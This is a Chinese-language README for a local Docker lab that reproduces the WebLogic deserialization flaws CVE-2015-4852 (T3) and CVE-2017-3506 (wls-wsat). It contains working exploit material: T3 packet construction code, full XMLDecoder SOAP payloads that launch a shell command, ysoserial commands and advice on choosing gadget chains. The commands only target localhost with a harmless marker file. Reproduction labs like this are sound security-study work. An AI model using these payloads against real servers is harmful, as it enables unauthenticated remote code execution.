# WebLogic CVE 复现环境

复现 **CVE-2015-4852**（T3 协议反序列化）和 **CVE-2017-3506**（wls-wsat 反序列化）。

两个漏洞共用同一个 WebLogic 10.3.6.0 Docker 容器。

---

## 快速开始

### 1. 启动 Docker Desktop

Windows 任务栏右下角 Docker 图标 → 确保状态为 **"Engine running"**。

### 2. 拉取镜像并启动容器

```powershell
cd D:\environment\products\java\Weblogic2

# 拉取镜像（只需执行一次）
docker compose pull

# 启动容器（首次启动 2-5 分钟）
docker compose up -d

# 查看启动日志
docker compose logs -f

# 等待看到：<Server state changed to RUNNING.>
# 然后 Ctrl+C 退出日志
```

验证服务：浏览器访问 http://localhost:7001/console

### 3. Python 依赖

```powershell
pip install -r requirements.txt
```

### 4. 验证漏洞

Docker 内的 WebLogic 是 Linux 环境，用 `touch /tmp/pwned` 等命令验证。

```powershell
# ===== CVE-2015-4852: T3 反序列化 =====
python cve-2015-4852\exploit.py 127.0.0.1 7001 "touch /tmp/t3_pwned"
docker compose exec weblogic ls -la /tmp/t3_pwned


# ===== CVE-2017-3506: wls-wsat 反序列化（默认 XMLDecoder）=====
python cve-2017-3506\exploit.py http://127.0.0.1:7001 "touch /tmp/wsat_pwned"
docker compose exec weblogic ls -la /tmp/wsat_pwned


# ===== CVE-2017-3506 备选：ysoserial 序列化方式 =====
python cve-2017-3506\exploit.py http://127.0.0.1:7001 "touch /tmp/wsat2_pwned" --serialized
```

---

## CVE-2015-4852：T3 协议反序列化 RCE

### 漏洞信息

| 项目 | 说明 |
|------|------|
| CVE编号 | CVE-2015-4852 |
| 影响版本 | 10.3.6.0, 12.1.2.0, 12.1.3.0, 12.2.1.0 |
| 漏洞端口 | 7001 (T3 协议) |
| 认证要求 | 无需认证 |
| 漏洞类型 | Java 反序列化 → 远程代码执行 |
| 利用条件 | T3 端口可达，目标 classpath 含 CommonsCollections 等可用 gadget |

### 漏洞原理

WebLogic 的 **T3 协议** 是 WebLogic 内部使用的专有通信协议，用于传输 Java 序列化对象。
协议处理流程如下：

```
客户端连接 → T3 握手协商版本 → 客户端发送 T3 请求消息 → 服务端反序列化消息中的 Java 对象
```

漏洞发生在 **服务端反序列化** 这一步。T3 协议将客户端发来的字节流直接交给
`ObjectInputStream.readObject()` 进行反序列化，**未对反序列化的类做任何白名单校验**。
攻击者可以将恶意构造的序列化对象（gadget chain）嵌入 T3 消息中，服务端反序列化时
自动触发 gadget chain 导致 RCE。

### T3 协议格式

#### 第一步：T3 握手

客户端连接 7001 端口后，首先发送协议版本协商字符串：

```
t3 12.2.1
AS:255
HL:19
MS:10000000

```

**字段说明：**

| 字段 | 值 | 含义 |
|------|-----|------|
| `t3` | 协议标识 | T3 协议 |
| `12.2.1` | 版本号 | 声称的 WebLogic 版本 |
| `AS:255` | Abbreviation Size | 缩写表大小上限 |
| `HL:19` | Header Length | T3 消息头长度 |
| `MS:10000000` | Max Message Size | 最大消息尺寸（约 256MB） |

服务端收到后返回类似 `HELO:10.3.6.0.false...` 的响应，确认协议版本和参数。

#### 第二步：T3 请求消息结构

握手完成后，客户端发送 T3 请求消息，二进制格式如下：

```
┌──────────────────────────────────────────────┐
│  4 bytes: 消息总长度 (big-endian int)        │  ← 不含自身这 4 字节
├──────────────────────────────────────────────┤
│  T3 Header (~140 bytes)                      │
│  ┌──────────────────────────────────────────┐│
│  │ 01 65          — T3 消息类型标记         ││
│  │ 01             — 协议版本               ││
│  │ FF FF FF FF... — 标志位                 ││
│  │ 00 00 00 71    — 缩写表长度 = 113       ││
│  │ 00 00 EA 60    — ...                    ││
│  │ ...            — 对象标识符、方法签名等   ││
│  └──────────────────────────────────────────┘│
├──────────────────────────────────────────────┤
│  序列化对象 (Java Serialization)             │
│  ┌──────────────────────────────────────────┐│
│  │ AC ED 00 05    — 序列化魔数              ││
│  │ ...            — 恶意 gadget chain       ││
│  └──────────────────────────────────────────┘│
└──────────────────────────────────────────────┘
```

**T3 Header** 实际上是从正常 WebLogic 客户端连接中抓包提取的，它模拟了
一个合法的 MBean 调用请求头。关键的利用思路是：

1. 抓取一个合法 T3 请求的 Header（例如调用 `weblogic.management.RuntimeServiceMBean` 的某个方法）
2. 保留 Header 不变，将后面的方法参数（序列化对象）替换为恶意 gadget chain
3. 服务端收到后，Header 通过校验，然后在反序列化"参数"时触发命令执行

### Payload 构造详解

#### Gadget Chain

WebLogic 10.3.6.0 的 classpath 中包含了旧版本的 **Apache Commons Collections 3.2.1**，
因此可以使用 `CommonsCollections1` ~ `CommonsCollections7` 这 7 个 gadget chain。

以 `CommonsCollections1` 为例，调用链为：

```
ObjectInputStream.readObject()
  └─ AnnotationInvocationHandler.readObject()
      └─ LazyMap.get()
          └─ ChainedTransformer.transform()
              └─ ConstantTransformer.transform()     → Runtime.class
              └─ InvokerTransformer.transform()       → Runtime.getRuntime()
              └─ InvokerTransformer.transform()       → Runtime.exec(cmd)
```

**链上关键类及其作用：**

| 类 | 作用 |
|----|------|
| `AnnotationInvocationHandler` | 入口，`readObject()` 触发 `memberValues.get()` |
| `LazyMap` | 装饰器，`get()` 时回调 `Transformer.transform()` |
| `ChainedTransformer` | 串联多个 Transformer，依次执行 |
| `ConstantTransformer` | 返回固定对象（这里是 `Runtime.class`） |
| `InvokerTransformer` | 反射调用方法（`getRuntime` → `exec`） |

#### ysoserial 生成 payload

```powershell
java -jar ysoserial.jar CommonsCollections1 "touch /tmp/pwned" > payload.ser
```

生成的 `payload.ser` 是一个完整的 Java 序列化对象，以 `AC ED 00 05`（Java 序列化魔数）开头，
包含了上述整个 gadget chain 的序列化数据。

#### 嵌入 T3 消息

exploit.py 中的 `build_t3_message()` 函数完成以下工作：

```python
# 1. T3 Header（从合法客户端抓包提取）
t3_header = (
    b"\x01\x65\x01\xff\xff\xff\xff\xff\xff\xff\xff"
    b"\x00\x00\x00\x71"        # 缩写表长度 = 113
    b"\x00\x00\xea\x60"        # ...
    b"\x00\x00\x00\x18"        # ...
    b"\x43\x2e\xc7\xa3"        # 对象标识符
    b"\x24\x25\x5d\x75"        # ...
    # ... (共约 140 字节)
)

# 2. 拼接: Header + 恶意序列化对象
data = t3_header + payload

# 3. 计算总长度并写入前 4 字节
length = struct.pack(">I", len(data) + 4)
packet = length + data
```

### 攻击数据流（完整）

```
Attacker                              WebLogic Server :7001
   │                                         │
   │──── TCP SYN ───────────────────────────>│
   │<─── TCP SYN-ACK ────────────────────────│
   │──── TCP ACK ───────────────────────────>│
   │                                         │
   │──── T3 handshake ──────────────────────>│
   │     "t3 12.2.1\nAS:255\nHL:19\n        │
   │      MS:10000000\n\n"                  │
   │                                         │
   │<─── T3 handshake response ───────────── │
   │     "HELO:10.3.6.0.false\n..."         │
   │                                         │
   │──── T3 message ───────────────────────>│
   │     [4B length][T3 Header][payload]    │
   │                                         │
   │                              ┌─────────────────┐
   │                              │ readObject()    │
   │                              │   ↓            │
   │                              │ gadget chain   │
   │                              │   ↓            │
   │                              │ Runtime.exec() │
   │                              └─────────────────┘
   │                                         │
   │<─── (connection hangs or closes) ───── │
```

---

## CVE-2017-3506：wls-wsat 组件反序列化 RCE

### 漏洞信息

| 项目 | 说明 |
|------|------|
| CVE编号 | CVE-2017-3506 |
| 影响版本 | 10.3.6.0, 12.1.3.0, 12.2.1.0, 12.2.1.1, 12.2.1.2 |
| 漏洞端点 | `/wls-wsat/CoordinatorPortType` 等多个 |
| 认证要求 | 无需认证 |
| 漏洞类型 | XMLDecoder 反序列化 → RCE |

### 漏洞原理

WebLogic 的 **wls-wsat**（WS-AtomicTransaction）组件是一个 Web Service，用于分布式
事务协调。它暴露了以下端点（均在 7001 端口）：

| 端点 | 功能 |
|------|------|
| `/wls-wsat/CoordinatorPortType` | 事务协调器 |
| `/wls-wsat/CoordinatorPortType11` | 事务协调器 v1.1 |
| `/wls-wsat/RegistrationPortTypeRPC` | 参与者注册 |
| `/wls-wsat/ParticipantPortType` | 参与者管理 |
| `/wls-wsat/RegistrationRequesterPortType` | 注册请求 |

这些端点接收 SOAP 消息，其中 **SOAP Header** 可包含一个 `<work:WorkContext>` 元素，
用于传递事务工作上下文。问题在于 WebLogic 使用 **`java.beans.XMLDecoder`** 来解析
WorkContext 中的 XML 内容——`XMLDecoder` 的 `readObject()` 方法可以根据 XML 描述
**直接实例化任意 Java 类并调用其方法**。

攻击者可以在 WorkContext 中写入描述 `ProcessBuilder` 的 XML，XMLDecoder 解析后
自动执行系统命令。

### XMLDecoder 工作原理

`java.beans.XMLDecoder` 是 Java 标准库中的一个类，用于将 XML 反序列化为 Java 对象。
它的 XML 语法支持以下操作：

```xml
<!-- 创建对象（无参构造） -->
<object class="java.lang.ProcessBuilder">
  <!-- 调用方法 -->
  <void method="start"/>
</object>

<!-- 创建数组 -->
<array class="java.lang.String" length="3">
  <!-- 设置数组元素 -->
  <void index="0"><string>cmd</string></void>
  <void index="1"><string>/c</string></void>
  <void index="2"><string>whoami</string></void>
</array>
```

### Payload 详解：方式一 - XMLDecoder + ProcessBuilder（默认方式）

这是最直接的利用方式，不需要外部工具，payload 自带完整攻击逻辑。

#### Payload 完整结构

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Header>
    <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
      <java version="1.8.0" class="java.beans.XMLDecoder">
        <object class="java.lang.ProcessBuilder">
          <array class="java.lang.String" length="3">
            <void index="0">
              <string>/bin/sh</string>
            </void>
            <void index="1">
              <string>-c</string>
            </void>
            <void index="2">
              <string>touch /tmp/pwned</string>
            </void>
          </array>
          <void method="start"/>
        </object>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>
```

#### 各层结构解析

**第一层：SOAP Envelope 框架**

| 元素 | 命名空间 | 作用 |
|------|----------|------|
| `soapenv:Envelope` | `http://schemas.xmlsoap.org/soap/envelope/` | SOAP 消息根 |
| `soapenv:Header` | 同上 | SOAP 头部（携带 WorkContext） |
| `soapenv:Body` | 同上 | SOAP 体（可为空） |

**第二层：WorkContext 包装**

| 元素 | 属性 | 作用 |
|------|------|------|
| `work:WorkContext` | `xmlns:work="http://bea.com/2004/06/soap/workarea/"` | 声明为 WebLogic Work Context |

**第三层：XMLDecoder 指令**

```xml
<java version="1.8.0" class="java.beans.XMLDecoder">
```
指示 wls-wsat 组件使用 XMLDecoder 解析内部 XML，等价于 Java 代码：
```java
XMLDecoder decoder = new XMLDecoder(inputStream);
decoder.readObject();
```

**第四层：恶意 Java 对象构造**

```xml
<object class="java.lang.ProcessBuilder">
  <array class="java.lang.String" length="3">
    <void index="0"><string>/bin/sh</string></void>
    <void index="1"><string>-c</string></void>
    <void index="2"><string>touch /tmp/pwned</string></void>
  </array>
  <void method="start"/>
</object>
```

XMLDecoder 解析这段 XML 时实际执行的 Java 等价代码：

```java
// 1. 创建 String[]: {"/bin/sh", "-c", "touch /tmp/pwned"}
String[] cmd = new String[3];
cmd[0] = "/bin/sh";
cmd[1] = "-c";
cmd[2] = "touch /tmp/pwned";

// 2. 创建 ProcessBuilder 并传入命令数组
ProcessBuilder pb = new ProcessBuilder(cmd);

// 3. 调用 start() 启动进程
pb.start();
```

#### HTTP 请求完整格式

```http
POST /wls-wsat/CoordinatorPortType HTTP/1.1
Host: 127.0.0.1:7001
Content-Type: text/xml;charset=UTF-8
SOAPAction:

<soapenv:Envelope xmlns:soapenv="...">
  <soapenv:Header>
    <work:WorkContext xmlns:work="...">
      <java version="1.8.0" class="java.beans.XMLDecoder">
        <object class="java.lang.ProcessBuilder">
          <array class="java.lang.String" length="3">
            <void index="0"><string>/bin/sh</string></void>
            <void index="1"><string>-c</string></void>
            <void index="2"><string>touch /tmp/pwned</string></void>
          </array>
          <void method="start"/>
        </object>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>
```

### Payload 详解：方式二 - ysoserial 序列化对象（--serialized 方式）

某些打了补丁的环境可能拦截了 `ProcessBuilder`，但仍可通过在 WorkContext 中
嵌入 **字节形式的序列化对象** 来绕过。

#### Payload 完整结构

```xml
<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/">
  <soapenv:Header>
    <work:WorkContext xmlns:work="http://bea.com/2004/06/soap/workarea/">
      <java>
        <object class="java.io.ByteArrayOutputStream">
          <void method="write">
            <array class="byte" length="1283">
              0xac 0xed 0x00 0x05 0x73 0x72 ... (ysoserial 生成的字节)
            </array>
          </void>
          <void method="close"/>
        </object>
        <object class="java.io.ObjectInputStream">
          <void method="readObject"/>
          <object class="java.io.ByteArrayInputStream">
            <void method="read"/>
          </object>
        </object>
      </java>
    </work:WorkContext>
  </soapenv:Header>
  <soapenv:Body/>
</soapenv:Envelope>
```

#### 执行流程

```
XMLDecoder 解析 WorkContext
       │
       ├─ ① 创建 ByteArrayOutputStream
       │     调用 write(byte[]) 写入 ysoserial 生成的 1283 字节
       │     调用 close()
       │
       ├─ ② 创建 ByteArrayInputStream
       │     传入 ByteArrayOutputStream.toByteArray() 作为数据源
       │
       └─ ③ 创建 ObjectInputStream
             调用 readObject() 反序列化字节流
                    │
                    └─ 触发 CommonsCollections gadget chain → RCE
```

这一步的关键在于：不是直接让 XMLDecoder 创建 ProcessBuilder，而是让 XMLDecoder
**重建一个 ObjectInputStream 读取 Embed 的序列化字节**，从而触发 gadget chain。

### 攻击数据流（完整）

```
Attacker                                  WebLogic Server :7001
   │                                             │
   │──── HTTP POST /wls-wsat/CoordinatorPortType ────>│
   │     Content-Type: text/xml                     │
   │     SOAPAction: ""                            │
   │                                              │
   │     <soapenv:Envelope>                       │
   │       <soapenv:Header>                       │
   │         <work:WorkContext>                   │
   │           <java ...XMLDecoder...>            │
   │             <object>ProcessBuilder</object>  │
   │             <void method="start"/>           │
   │           </java>                            │
   │         </work:WorkContext>                  │
   │       </soapenv:Header>                     │
   │     </soapenv:Envelope>                     │
   │                                              │
   │                                   ┌──────────────────────┐
   │                                   │ 1. 接收 SOAP 请求   │
   │                                   │ 2. 提取 WorkContext │
   │                                   │ 3. XMLDecoder 解析  │
   │                                   │    <object> 标签     │
   │                                   │    → new ProcessBuilder │
   │                                   │ 4. <void method="start">│
   │                                   │    → pb.start()    │
   │                                   │ 5. 命令执行        │
   │                                   └──────────────────────┘
   │                                              │
   │<──── HTTP 500 (或超时/连接断开) ──────────────│
```

---

## Gadget Chain 补充

### 如何判断目标可用哪些 Gadget

WebLogic 10.3.6.0 的 classpath 默认包含以下存在 gadget 的库：

| 库 | 版本 | 可用 Gadget |
|----|------|-------------|
| Apache Commons Collections | 3.2.1 | CC1 ~ CC7 |
| Spring Framework | (取决于部署的应用) | Spring1, Spring2 |
| JDK | 1.7 / 1.8 | Jdk7u21 |

### 常见替代 Gadget 及适用场景

| Gadget | 适用条件 | 特点 |
|--------|----------|------|
| `CommonsCollections1` | CC 3.x | 经典，最广泛适用 |
| `CommonsCollections5` | CC 3.x | 不依赖 `AnnotationInvocationHandler`，绕过某些限制 |
| `CommonsCollections6` | CC 3.x | 使用 `HashSet` 入口，适用于高版本 JDK |
| `Jdk7u21` | JDK ≤ 7u21 | 无需第三方库即可利用 |
| `Spring1` | classpath 含 spring-core | 另一种入口方式 |

### 手工指定 Gadget

修改 exploit.py 中的 `GADGET` 变量，或通过命令行指定：

```powershell
# 修改 exploit.py 第 19 行
GADGET = "CommonsCollections5"
```

---

## 目录结构

```
Weblogic2/
├── docker-compose.yml           # WebLogic 10.3.6.0 Docker 编排
├── Dockerfile                    # 备用：从 Oracle 安装包构建镜像
├── requirements.txt              # Python 依赖
├── README.md
├── cve-2015-4852/
│   └── exploit.py                # T3 反序列化利用 (ysoserial + T3 协议)
└── cve-2017-3506/
    └── exploit.py                # wls-wsat 利用 (双模式: XMLDecoder / ysoserial)
```

## 常见问题

### Docker 镜像拉取失败

```powershell
# 尝试备选镜像，修改 docker-compose.yml 中的 image：
#   ismaleiva90/weblogic:10.3.6
#   hanc00l/weblogic:10.3.6
```

### WebLogic 启动慢

首次启动 2-5 分钟属正常。查看进度：

```powershell
docker compose logs -f weblogic | grep -E "(RUNNING|ERROR|FAILED)"
```

### ysoserial 下载失败

手动下载后放到对应 exploit 目录：

```powershell
# 下载地址
https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-0.0.6-all.jar

# 放到
D:\environment\products\java\Weblogic2\cve-2015-4852\ysoserial.jar
D:\environment\products\java\Weblogic2\cve-2017-3506\ysoserial.jar
```
